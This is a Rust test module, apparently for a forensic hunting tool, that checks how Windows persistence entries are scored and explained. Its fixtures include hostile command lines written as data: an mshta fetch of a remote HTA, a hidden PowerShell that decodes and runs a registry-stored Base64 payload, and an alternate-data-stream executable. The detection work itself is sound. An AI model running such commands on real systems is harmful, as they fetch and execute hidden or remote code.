        let kept: std::collections::BTreeMap<String, String> = [("H1002", "off"), ("H1027", "high"), ("H0000", "off"), ("H3013", "loud")].iter().map(|(a, b)| (a.to_string(), b.to_string())).collect();
        let read = rule_settings(&kept);
        assert_eq!(read.len(), 2);
        assert_eq!((read["H1002"].label(), read["H1027"].label()), ("off", "high"));
    }

    #[test]
    fn high_rule_stock_candidate_and_baseline() {
        diag::clear();
        let b = parse_baseline("2026-10-01").unwrap();
        let events = vec![
            ev("H", "windows:persistence:registry_run_key", "mshta http://x/a.hta", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:registry_run_key", "C:\\Windows\\system32\\SecurityHealthSystray.exe", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:registry_run_key", "\"C:\\Program Files\\Vendor\\tool.exe\" /tray", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:registry_run_key", "\"C:\\Program Files\\Vendor\\old.exe\" /tray", "2026-01-28 12:00:00.000"),
            ev("H", "windows:persistence:deleted:registry_run_key", "\"C:\\Program Files\\Vendor\\gone.exe\"", ""),
        ];
        let (v, r) = evaluate(&events, &HuntSettings { baseline: Some(b), ..Default::default() });
        assert_eq!(v[0].hunt, Hunt::Significant, "a high rule writes significant");
        assert!(v[0].score >= 29, "H1001 never fired on the Windows reference: the bound it gives: {:?}", v[0]);
        assert!(v[0].reasons[0].starts_with("rule H1001 (high): "), "{:?}", v[0].reasons);
        let why = v[0].hunt_why();
        assert!(why.ends_with("; written after the baseline"), "{why}");
        let clauses: Vec<&str> = why.split("; ").collect();
        let rules = clauses.iter().take_while(|c| c.starts_with("rule ")).count();
        assert!(rules >= 1 && clauses[rules..].iter().all(|c| !c.starts_with("rule ")), "rules first, then the words: {why}");
        assert_eq!(v[1].hunt, Hunt::Habitual, "{:?}", v[1]);
        assert_eq!(v[1].hunt_score(), "0");
        assert!(v[1].reasons.iter().any(|x| x == "stock Windows entry"));
        assert_eq!(v[2].hunt, Hunt::Candidate);
        assert!(v[2].reasons.iter().any(|x| x == "written after the baseline"));
        assert_eq!(v[3].hunt, Hunt::Baseline, "{:?}", v[3]);
        assert_eq!(v[3].score, 0);
        assert!(v[2].score < 13, "candidate, q above alpha: {:?}", v[2]);
        assert_eq!(v[4].score, measured::points("H3014", Os::Windows) as u8, "deleted: the low rule H3014, its measured points: {:?}", v[4]);
        assert!(v[3].reasons.iter().any(|x| x == "before the baseline"));
        assert_eq!(v[4].hunt, Hunt::Candidate);
        assert!(v[4].reasons.iter().any(|x| x == "deleted"));
        assert_eq!(r.significant, 1);
        assert_eq!(r.rule_high, 1);
        assert_eq!(r.rule_medium, 0);
        assert_eq!(r.candidate, 2);
        assert_eq!(r.habitual, 1);
        assert_eq!(r.baseline, 1);
        assert_eq!(r.stock, 1);
        assert!(diag::has("ERR_HUNT_SUMMARY"));
        assert!(diag::has("ERR_HUNT_AFTER_BASELINE"));
    }

    #[test]
    fn rules_write_the_shared_words_and_say_so_in_hunt_why() {
        diag::clear();
        let events = vec![ev("H", "windows:persistence:scheduled_task", "powershell -nop -w hidden -File C:\\Users\\bob\\Documents\\a.ps1", "2026-10-28 12:00:00.000")];
        let (v, r) = evaluate(&events, &HuntSettings::default());
        // H1002 medium + H1009 high + H3003 medium -> significant because of the high, which comes first
        assert_eq!(v[0].hunt, Hunt::Significant, "{:?}", v[0]);
        assert!(v[0].reasons[0].starts_with("rule H1009 (high): "), "strongest rule first: {:?}", v[0].reasons);
        assert!(v[0].reasons[1].starts_with("rule H") && v[0].reasons[1].contains(" (medium): "), "{:?}", v[0].reasons);
        let ids: Vec<String> = v[0].reasons.iter().filter_map(|r| r.strip_prefix("rule ")).map(|r| r.split(' ').next().unwrap().to_string()).collect();
        assert!(ids.len() >= 3, "{ids:?}");
        // (each rule its measured points, and the three that read the folder the heaviest of theirs once)
        let fired: Vec<&'static Rule> = ids.iter().map(|id| rules::by_id(id).unwrap()).collect();
        let expected = rules::points_of(&fired, |id| measured::points(id, Os::Windows));
        assert!(expected < ids.iter().map(|id| measured::points(id, Os::Windows)).sum::<u32>(), "{ids:?}");
        assert_eq!(v[0].score as u32, expected.min(100), "{ids:?}");
        assert_eq!(r.rule_high, 1);
        // a medium rule alone: candidate, its measured points
        let events = vec![ev("H", "windows:persistence:registry_run_key", "\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --tray", "2026-10-28 12:00:00.000")];
        let (v, r) = evaluate(&events, &HuntSettings::default());
        assert_eq!(v[0].hunt, Hunt::Candidate, "a medium rule writes candidate: {:?}", v[0]);
        assert_eq!(v[0].score as u32, measured::points("H3008", Os::Windows));
        assert!(v[0].hunt_why().starts_with("rule H3008 (medium): "), "{}", v[0].hunt_why());
        assert_eq!(r.rule_medium, 1);
        // a low rule alone on a row no test judged (one host, no baseline): candidate, its measured points
        let events = vec![ev("H", "windows:persistence:registry_run_key", "C:\\updater.exe", "2026-10-28 12:00:00.000")];
        let (v, r) = evaluate(&events, &HuntSettings::default());
        assert_eq!(v[0].hunt, Hunt::Candidate, "{:?}", v[0]);
        assert_eq!(v[0].score as u32, measured::points("H3015", Os::Windows));
        assert!(v[0].hunt_why().starts_with("rule H3015 (low): Image in the drive root [T1036]"), "{}", v[0].hunt_why());
        assert_eq!(r.rule_high + r.rule_medium, 0, "a low rule is neither");
        // a rule measured common on the system would be noise (no state, no points, its clause);
        // none is on either reference today, so a high rule that fires counts with its measured points
        let events = vec![ev("H", "windows:persistence:registry_run_key", "C:\\Users\\bob\\x.txt:evil.exe", "2026-10-28 12:00:00.000")];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        assert!(v[0].reasons.iter().any(|x| x.starts_with("rule H1011 ")), "{:?}", v[0]);
        assert_eq!(v[0].hunt, Hunt::Significant, "{:?}", v[0]);
        assert!(measured::counts("H1011", Os::Windows));
        assert!(v[0].score as u32 >= measured::points("H1011", Os::Windows), "{:?}", v[0]);
        // a medium rule on a stock entry: stock vouches for it, habitual, 0
        let events = vec![ev("H", "windows:persistence:registry_run_key", "C:\\Windows\\system32\\SecurityHealthSystray.exe", "2026-10-28 12:00:00.000")];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        assert_eq!(v[0].hunt, Hunt::Habitual);
        assert_eq!(v[0].score, 0);
        // never the old words
        for v in evaluate(&events, &HuntSettings::default()).0 {
            assert!(!matches!(v.hunt.label(), "malicious" | "suspicious"));
        }
    }

    #[test]
    fn significant_from_statistics_alone() {
        diag::clear();
        let mut events = Vec::new();
        for h in 0..40 {
            for s in 0..30 {
                events.push(ev(&format!("H{h:02}"), "windows:persistence:windows_service", &format!("\"C:\\Program Files\\Vendor{s}\\svc.exe\""), &format!("2026-01-{:02} 10:{:02}:00.000", 1 + s % 20, s)));
            }
        }
        events.push(ev("H07", "windows:persistence:windows_service", "\"C:\\Program Files\\Updater\\a1b2c3d4e5f6.exe\"", "2026-10-05 03:12:00.000"));
        let (v, r) = evaluate(&events, &HuntSettings::default());
        let last = v.last().unwrap();
        // one low rule (random name) is not enough for suspicious; the statistics make it significant
        assert_eq!(last.hunt, Hunt::Significant, "{:?}", last);
        let low = measured::points("H3013", Os::Windows) as f64;
        // 1,200 reference rows and none as unusual: one in 1,201, 31 points,
        // more than the low rule's own
        assert!(last.score as f64 >= low, "at least the low rule ({low}): {:?}", last);
        assert!(last.score >= 30, "the test's rarity, one in the reference: {:?}", last);
        assert!(last.q.is_some_and(|q| q <= 0.05), "{:?}", last);
        assert!(last.reasons[0].starts_with("rule H3013 (low): "), "the rule's clause first: {:?}", last.reasons);
        assert!(last.reasons[1].starts_with("rare among "), "then the test's, in words: {:?}", last.reasons);
        assert!(last.reasons.iter().any(|x| x.contains("on 1 of 40 hosts")), "{:?}", last.reasons);
        assert_eq!(r.significant, 1);
        // the rest are on every host: habitual, p = 1
        assert!(v[..v.len() - 1].iter().all(|x| x.hunt == Hunt::Habitual && x.score == 0), "{:?}", v[0]);
        assert!(v[0].reasons.iter().any(|x| x == "on 40 of 40 hosts"), "{:?}", v[0]);
        assert_eq!(r.habitual, v.len() - 1);
    }

    #[test]
    fn a_candidate_of_the_test_alone_says_why() {
        diag::clear();
        // two hosts, no baseline: what only one of them has is put to the test
        let mut events = Vec::new();
        for h in ["A", "B"] {
            for s in 0..30 {
                events.push(ev(h, "windows:persistence:windows_service", &format!("\"C:\\Program Files\\Vendor{s}\\svc.exe\""), &format!("2026-01-{:02} 10:{:02}:00.000", 1 + s % 20, s)));
            }
        }
        // one more of the same kind on one host only: nothing rare about it, no rule
        events.push(ev("A", "windows:persistence:windows_service", "\"C:\\Program Files\\Only Here\\svc.exe\"", "2026-01-05 10:40:00.000"));
        let (v, _) = evaluate(&events, &HuntSettings::default());
        let last = v.last().unwrap();
        assert_eq!(last.hunt, Hunt::Candidate, "{:?}", last);
        assert!(!last.reasons.iter().any(|x| x.starts_with("rule ")), "no rule spoke: {:?}", last.reasons);
        assert_eq!(last.reasons[0], "on 1 of 2 hosts", "{:?}", last.reasons);
        assert!(last.reasons[1].starts_with("tested, not rare among 60 windows_service row(s) (p="), "{:?}", last.reasons);
        // whatever the hunt flags, it says why
        for (e, x) in events.iter().zip(&v) {
            assert!(!matches!(x.hunt, Hunt::Candidate | Hunt::Significant) || !x.hunt_why().is_empty(), "flagged with no reason: {:?} {:?}", e.commandline, x);
        }
    }

    /// A p under one in a thousand keeps its leading digits: the score is read
    /// from it again, and `0.000` would say nothing.
    #[test]
    fn a_small_p_is_written_with_its_leading_digits() {
        assert_eq!(share_text(1.0 / 2401.0), "4.16e-4");
        assert_eq!(share_text(0.0128), "0.013");
        assert_eq!(share_text(0.412), "0.412");
        assert_eq!(share_text(1.0), "1.000");
        assert_eq!(share_text(0.0), "0.000");
    }

    /// Whatever the hunt flags, its score is laid out from what the row says
    /// (`--why`): a row the test judged and did not find rare carries the
    /// test's clause, with a baseline and with a rule too.
    #[test]
    fn the_score_of_a_flagged_row_is_laid_out_from_what_the_row_says() {
        diag::clear();
        const RUN: &str = "windows:persistence:registry_run_key";
        let b = parse_baseline("2026-10-01").unwrap();
        let mut events = vec![
            // no rule, written after the baseline: its points are the test's
            ev("H", RUN, "\"C:\\Program Files\\Vendor\\tool.exe\" /tray", "2026-10-28 12:00:00.000"),
            ev("H", RUN, "mshta http://x/a.hta", "2026-10-28 12:00:00.000"),
            ev("H", RUN, "C:\\Users\\bob\\AppData\\Roaming\\x\\x.exe", "2026-10-28 12:00:00.000"),
            ev("H", "windows:persistence:deleted:registry_run_key", "\"C:\\Program Files\\Vendor\\gone.exe\"", ""),
        ];
        for s in 0..40 {
            events.push(ev("H", RUN, &format!("\"C:\\Program Files\\Vendor{s}\\app.exe\""), &format!("2026-01-{:02} 10:{:02}:00.000", 1 + s % 20, s)));
        }
        let (v, _) = evaluate(&events, &HuntSettings { baseline: Some(b), ..Default::default() });
        assert_eq!(v[0].hunt, Hunt::Candidate, "{:?}", v[0]);
        assert!(v[0].score == 0 || v[0].reasons.iter().any(|x| x.starts_with("tested, not rare among ")), "points of the test with no clause of the test: {:?}", v[0]);
        let mut flagged = 0;
        for (e, x) in events.iter().zip(&v) {
            if !matches!(x.hunt, Hunt::Candidate | Hunt::Significant) {
                continue;
            }
            flagged += 1;
            let laid = explain::breakdown(&e.artifact, x.hunt.label(), &x.hunt_score(), &x.hunt_why());
            assert!(laid.adds_up, "{:?}: {} point(s) from `{}` laid out as {:?}", e.commandline, x.score, x.hunt_why(), laid);
        }
        assert!(flagged >= 4, "{flagged}");
    }

    /// A deleted value of no known key that names a file of a program gets
    /// nothing from being gone, whatever else fired: the row says so, and
    /// `--why` does not count `H3014`.
    #[test]
    fn being_gone_is_not_counted_on_a_loose_value_when_another_rule_speaks() {
        diag::clear();
        const MARKER: &str = "a value of no known key that names a file of an installed program";
        let loose = |cmd: &str| Event { source_file: "SOFTWARE:deleted value (Default) (key unknown)".into(), ..ev("H", "windows:persistence:deleted:deleted_registry_persistence", cmd, "") };
        let events = vec![loose("C:\\Windows\\system32\\coreupdater.exe"), loose("\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\""), loose("ole32.dll")];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        for (e, x) in events.iter().zip(&v) {
            let why = x.hunt_why();
            assert!(!why.contains("rule H3014 ") || why.contains(MARKER), "{why}");
            assert!(why.matches(MARKER).count() <= 1, "said once: {why}");
            let laid = explain::breakdown(&e.artifact, x.hunt.label(), &x.hunt_score(), &why);
            assert!(laid.adds_up, "{:?}: {} point(s) from `{why}` laid out as {laid:?}", e.commandline, x.score);
            assert!(laid.parts.iter().all(|p| p.id != "H3014" || p.counted == explain::Counted::No), "{laid:?}");
        }
    }

    #[test]
    fn known_good_csv_makes_the_row_habitual() {
        diag::clear();
        let dir = std::env::temp_dir().join(format!("faramir_hunt_kg_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("clean.csv");
        std::fs::write(
            &p,
            "\"timestamp\",\"computer\",\"artifact\",\"event_id\",\"pid\",\"subject_username\",\"target_username\",\"processname\",\"commandline\",\"parentprocessname\"\n\
             \"\",\"CLEAN\",\"windows:persistence:registry_run_key\",0,0,\"\",\"\",\"\",\"C:\\Program Files\\Vendor\\tool.exe /tray\",\"\"\n",
        )
        .unwrap();
        let b = parse_baseline("2026-10-01").unwrap();
        let events = vec![ev("H", "windows:persistence:registry_run_key", "C:\\Program Files\\Vendor\\tool.exe /tray", "2026-10-28 12:00:00.000")];
        let (v, r) = evaluate(&events, &HuntSettings { baseline: Some(b), known_good: vec![p], ..Default::default() });
        assert_eq!(v[0].hunt, Hunt::Habitual, "{:?}", v[0]);
        assert_eq!(r.known_good, 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
    /// The persistence of the public case "The Stolen Szechuan Sauce", as its
    /// hives give it: every row of the attacker is flagged, and what Windows
    /// deletes by itself all day is not.
    #[test]
    fn the_stolen_szechuan_sauce() {
        let mut gone = ev("DC01", "windows:persistence:deleted:windows_service", r"cmd.exe /c echo pmhrio > \\.\pipe\pmhrio", "");
        gone.source_file = r"system:deleted key ControlSet001\Services\pmhrio\ImagePath".into();
        let mut per_user = ev("DC01", "windows:persistence:deleted:windows_service", "CDPUserSvc_8620f6", "");
        per_user.source_file = r"system:deleted key ControlSet001\Services\CDPUserSvc_8620f6".into();
        let events = vec![
            ev("DC01", "windows:persistence:windows_service", r"C:\Windows\System32\coreupdater.exe", ""),
            ev("DC01", "windows:persistence:registry_run_key", r#"%COMSPEC% /b /c start /b /min powershell -nop -w hidden -c "sleep 0; iex([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String((Get-Item 'HKLM:Software\9sEoCawv').GetValue('45SVAG2o'))))""#, ""),
            gone,
            per_user,
            ev("DC01", "windows:persistence:deleted:deleted_registry_persistence", r"C:\Windows\system32\svchost.exe -k DevicesFlow", ""),
            ev("DC01", "windows:persistence:windows_service", r"C:\Windows\System32\spoolsv.exe", ""),
            ev("DC01", "windows:persistence:deleted:deleted_registry_persistence", r"C:\Windows\system32\coreupdater.exe", ""),
        ];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        assert_eq!(v[0].hunt, Hunt::Candidate, "{:?}", v[0]);
        assert!(v[0].hunt_why().contains("H1026") && !v[0].hunt_why().contains("stock"), "{:?}", v[0]);
        assert_eq!(v[1].hunt, Hunt::Significant, "{:?}", v[1]);
        assert_eq!(v[2].hunt, Hunt::Significant, "{:?}", v[2]);
        assert!(v[2].hunt_why().contains("H1025") && v[2].hunt_why().contains("deleted"), "{:?}", v[2]);
        assert!(v[1].score > v[2].score && v[2].score > v[0].score, "{} {} {}", v[1].score, v[2].score, v[0].score);
        // gone, and the system's own: said, and not a candidate
        for i in [3, 4] {
            assert_eq!(v[i].hunt, Hunt::Habitual, "{:?}", v[i]);
            assert_eq!(v[i].score, 0);
            assert!(v[i].hunt_why().contains("deleted"), "{:?}", v[i]);
        }
        assert!(v[3].hunt_why().contains(known_good::PER_USER_SERVICE));
        assert_eq!(v[5].hunt, Hunt::Habitual, "{:?}", v[5]);
        // gone, in the folder of the system, under a name that is not the system's
        assert_eq!(v[6].hunt, Hunt::Candidate, "{:?}", v[6]);
        assert!(v[6].score as u32 >= measured::points("H1026", normalize::Os::Windows), "{:?}", v[6]);
    }

    /// A module left beside the ones IIS installs, and a managed module of
    /// anybody's, are candidates; the modules IIS and ASP.NET bring are not.
    #[test]
    fn a_module_iis_does_not_install_is_a_candidate_and_its_own_are_habitual() {
        const IIS: &str = "windows:persistence:iis_module";
        let events = vec![
            ev("WEB01", IIS, r"%windir%\System32\inetsrv\cachuri.dll", ""),
            ev("WEB01", IIS, "System.Web.Security.FormsAuthenticationModule", ""),
            ev("WEB01", IIS, r"%windir%\System32\inetsrv\cache64.dll", ""),
            ev("WEB01", IIS, "Contoso.Web.Hooks.RequestTap, Contoso.Web.Hooks", ""),
            ev("WEB01", IIS, r"C:\ProgramData\iis\cache64.dll", ""),
        ];
        let (v, _) = evaluate(&events, &HuntSettings::default());
        for stock in [0, 1] {
            assert_eq!((v[stock].hunt, v[stock].score), (Hunt::Habitual, 0), "{:?}", v[stock]);
        }
        assert_eq!(v[2].hunt, Hunt::Candidate, "{:?}", v[2]);
        assert!(v[2].hunt_why().contains("rule H1028 (medium): IIS module that IIS does not install [T1505.004]"), "{}", v[2].hunt_why());
        assert!(v[2].score as u32 >= measured::points("H1028", normalize::Os::Windows), "{:?}", v[2]);
        assert_eq!(v[3].hunt, Hunt::Candidate, "{:?}", v[3]);
        assert!(v[3].hunt_why().contains("rule H1029 (medium): Managed IIS module that is not of the .NET Framework [T1505.004]"), "{}", v[3].hunt_why());
        assert!(v[3].score as u32 >= measured::points("H1029", normalize::Os::Windows), "{:?}", v[3]);
        // outside the system folders the folder speaks, as before: one high rule, and not this one
        assert_eq!(v[4].hunt, Hunt::Significant, "{:?}", v[4]);
        assert!(v[4].hunt_why().contains("H1008") && !v[4].hunt_why().contains("H1028"), "{}", v[4].hunt_why());
    }
}
